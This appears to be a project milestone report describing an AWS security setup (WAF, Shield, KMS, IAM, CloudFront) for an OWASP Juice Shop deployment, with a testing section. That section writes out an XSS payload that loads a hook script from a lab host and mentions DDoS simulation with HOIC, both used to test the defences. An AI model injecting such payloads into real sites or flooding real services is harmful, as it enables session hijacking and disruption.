### Milestone 4: System Implementation - Comprehensive AWS Security Architecture

#### Introduction
In Milestone 4, the focus is on implementing a comprehensive security architecture for our AWS-based cloud environment. The goal is to protect web applications hosted on AWS from a wide range of threats, including common web exploits, Distributed Denial of Service (DDoS) attacks, unauthorized access, and data breaches. This document details the configuration and integration of various AWS security services such as AWS Web Application Firewall (WAF), AWS Shield, AWS Key Management Service (KMS), and AWS Identity and Access Management (IAM), along with how they work together to form a robust defense system.

---

#### 1. **AWS Web Application Firewall (WAF) Configuration**
   - **Objective:** To defend the web application against common vulnerabilities like SQL injection, cross-site scripting (XSS), and other OWASP Top 10 threats that could compromise the application's integrity, availability, and security.
   - **Steps:**
     1. **Creating and Configuring a Web ACL:**
        - *Setup*: A Web ACL named "JuiceShopWAF" was created and linked to the Application Load Balancer (ALB) to filter and manage incoming traffic (see `g65.png`).
        - *Managed Rules*: Several AWS Managed Rule Groups were added to the Web ACL, including the AWS Managed Rules for SQL Injection, Admin Protection, and the Core Rule Set. These rules are crucial for blocking known attack vectors and ensuring that only legitimate traffic reaches the application (see `g65.png` and `c18.png`).
        - *SQL Injection Protection*: A specific rule was enabled to block SQL injection attempts, a critical measure to protect against unauthorized database access (see `c18.png`).

     2. **Monitoring with CloudWatch:**
        - *Logging and Metrics*: CloudWatch was configured to monitor and log all traffic passing through the WAF. This enables real-time analysis and long-term logging of traffic patterns, helping in identifying and responding to security incidents (see `wgs.png`).

<img width="639" alt="g65" src="https://github.com/user-attachments/assets/05360c63-5498-4edc-b098-55ce02452d87">
<img width="414" alt="c18" src="https://github.com/user-attachments/assets/14b88533-ed9a-4b9e-bf2d-a095b9cfe58a">
<img width="448" alt="wgs" src="https://github.com/user-attachments/assets/5eace0fa-feb7-412e-873a-03c0a82e9405">

---

#### 2. **AWS Shield for DDoS Protection**
   - **Objective:** To safeguard the application against Distributed Denial of Service (DDoS) attacks, ensuring that it remains accessible and responsive even under extreme traffic conditions.
   - **Steps:**
     1. **Enabling AWS Shield Advanced:**
        - *Shield Subscription*: AWS Shield Advanced was enabled to provide enhanced DDoS protection. This includes access to advanced threat detection, real-time metrics, and automatic DDoS attack mitigation (see `dfsdfsdf.png`).
        - *Global Threat Dashboard*: The Shield Advanced dashboard was enabled, providing a centralized view of global threat activity and real-time mitigation data. This is essential for tracking potential threats and understanding their impact on the application (see `dfsdfsdf.png`).

<img width="417" alt="dfsdfsdf" src="https://github.com/user-attachments/assets/961d8208-ed7e-44fb-ada7-d6f5ac652da5">


---

#### 3. **AWS Key Management Service (KMS) for Data Encryption**
   - **Objective:** To securely manage encryption keys for data stored in AWS, ensuring that sensitive information is protected at rest.
   - **Steps:**
     1. **Creating KMS Keys:**
        - *Key Creation*: A symmetric key was created using AWS KMS to encrypt and decrypt data. This key is central to securing data stored in AWS services like S3 and RDS (see `qwe.png` and `oxb.png`).
        - *Permissions Setup*: Appropriate IAM roles were assigned to manage and use the KMS keys. These roles ensure that only authorized users and services can encrypt and decrypt data, adding an additional layer of security (see `wgs.png` and `jgfr.png`).

     2. **Configuring S3 Bucket Encryption:**
        - *S3 Encryption Setup*: The S3 bucket was configured to use the KMS key for server-side encryption of all objects stored within the bucket. This setup ensures that all data at rest is encrypted, reducing the risk of data breaches (see `qwe.png` and `l.png`).

<img width="993" alt="qwe" src="https://github.com/user-attachments/assets/c4c25b4b-c5cf-4783-aa77-ef9923e4ff6e">
<img width="1319" alt="oxb" src="https://github.com/user-attachments/assets/1414b7ed-d41c-43aa-bf2f-60b6d9a7fe3f">
<img width="1299" alt="jgfr" src="https://github.com/user-attachments/assets/0d8167ca-ff5b-4dcd-968c-919eb0ec9135">
<img width="630" alt="l" src="https://github.com/user-attachments/assets/bbf19c15-f981-4f01-8370-58c7000a2480">


---

#### 4. **Identity and Access Management (IAM)**
   - **Objective:** To enforce strict access control policies, ensuring that only authorized users and roles have access to AWS resources and services.
   - **Steps:**
     1. **User Group and Role Management:**
        - *Group Creation*: User groups were created with specific roles assigned to manage access to AWS resources. This step ensures that permissions are granted based on the principle of least privilege, reducing the attack surface (see `zxc.png` and `z.png`).
        - *Policy Assignment*: Managed policies were attached to these user groups and roles, defining what actions they can perform within AWS. This setup helps in maintaining a secure and organized access control structure (see `z.png`).

     2. **IAM Role Permissions:**
        - *Role Permissions*: Custom roles were configured to handle tasks such as managing KMS keys, accessing S3 buckets, and interacting with EC2 instances. These roles are tailored to meet the specific security needs of the environment (see `zxc.png`).

<img width="489" alt="zxc" src="https://github.com/user-attachments/assets/dfc49dd4-5da4-488e-9144-b0c9cb840cf4">
<img width="762" alt="z" src="https://github.com/user-attachments/assets/469e0a1c-bb62-49ce-8e97-d446613700ff">

---

#### 5. **AWS CloudFront Integration**
   - **Objective:** To optimize content delivery and enhance security by integrating AWS CloudFront with the web application, particularly for secure and efficient delivery of static and dynamic content.
   - **Steps:**
     1. **Creating a CloudFront Distribution:**
        - *Distribution Setup*: A CloudFront distribution was created and linked to the Application Load Balancer. This setup enhances the performance and security of content delivery by caching frequently accessed content at edge locations (see `qwe.png`).
        - *Cache Behavior Configuration*: Cache policies were configured to enforce HTTPS, control cache headers, and manage viewer protocol policies. This ensures that content is delivered securely and efficiently to users (see `z.png` and `l.png`).

     2. **Origin Shield Enablement:**
        - *Origin Shield*: Enabled Origin Shield to reduce the load on the origin server and improve the availability of the application during high traffic periods. This helps in managing traffic more effectively and protects against DDoS attacks (see `qwe.png`).

<img width="762" alt="z" src="https://github.com/user-attachments/assets/0bac80bf-85d0-4306-bd47-3e52fc3df598">
<img width="630" alt="l" src="https://github.com/user-attachments/assets/fc452c35-79df-4717-ac50-fe46fce82463">
<img width="993" alt="qwe" src="https://github.com/user-attachments/assets/3c11582d-6052-467f-8b8a-619423311896">

---

#### 6. **Testing and Validation**
   - **Objective:** To validate that the implemented security measures effectively protect the application and meet the security requirements.
   - **Steps:**
     1. **Simulating Attacks:**
        - **DDoS Simulation:** A DDoS attack simulation was conducted using tools like High Orbit Ion Cannon (HOIC) to test the effectiveness of AWS Shield and WAF in mitigating large-scale attacks (see `tyu.png`).
        - **SQL Injection Testing:** SQL injection attempts were simulated to ensure that the WAF rules correctly block malicious queries and protect the database from unauthorized access (see `c18.png`).
        - **XSS Attack Simulation:**
            - **Attack Setup:** Multiple XSS attacks were simulated by injecting a script tag into the OWASP Juice Shop’s review section. The script `<script src="http://10.0.2.15:3000/hook.js"></script>` was used to load a JavaScript file from an external server (see `a.png`, `b.png`, `c.png`, `d.png`, and `g.png`).
            - **Results:** In some instances, the XSS payload was processed and executed, which triggered an alert box (see `e.png`). This highlighted a vulnerability in the application’s ability to sanitize user inputs.
            - **Mitigation:** To address this, a custom AWS WAF rule was created to block query strings containing suspicious elements like "iframe" and script tags (see `h.png`). This was confirmed by examining the URL bar showing the malicious payload, demonstrating the type of requests the WAF is configured to handle (see `i.png`).

<img width="431" alt="d" src="https://github.com/user-attachments/assets/01040df3-b9a9-46ac-8458-5dba326dd4ba">
<img width="1117" alt="g" src="https://github.com/user-attachments/assets/ef8da5af-c478-45ad-b700-c9852bfa9d4a">


     2. **Monitoring and Analysis:**
        - **CloudWatch Monitoring:** Monitored the application’s performance and security through CloudWatch, ensuring that the security configurations are working as expected. Metrics such as request counts, error rates, and blocked threats were analyzed to confirm the robustness of the setup (see `dfsdfsdf.png`).

<img width="417" alt="dfsdfsdf" src="https://github.com/user-attachments/assets/0a6dc824-cd8c-4131-a92d-fd57fea931c5">
<img width="414" alt="c18" src="https://github.com/user-attachments/assets/0e182db4-a3ae-4114-8a8c-4987f92855d0">
<img width="775" alt="tyu" src="https://github.com/user-attachments/assets/105d93bf-9946-41c7-a050-ada8b20d13e3">


---

### Conclusion
The comprehensive security architecture implemented in Milestone 4 leverages multiple AWS services to create a robust, multi-layered defense system. By integrating AWS WAF, Shield, KMS, and IAM, we have effectively secured the web application against a wide range of threats, from SQL injections and DDoS attacks to unauthorized access and data breaches. Each configuration step has been thoroughly tested and validated, ensuring that the environment is secure and resilient against potential threats.

The accompanying screenshots provide visual documentation of the configuration process and the AWS service interfaces, offering a detailed view of the security architecture and its implementation. This milestone not only meets the immediate security needs of the application but also establishes a foundation for ongoing security management and improvement in the cloud environment.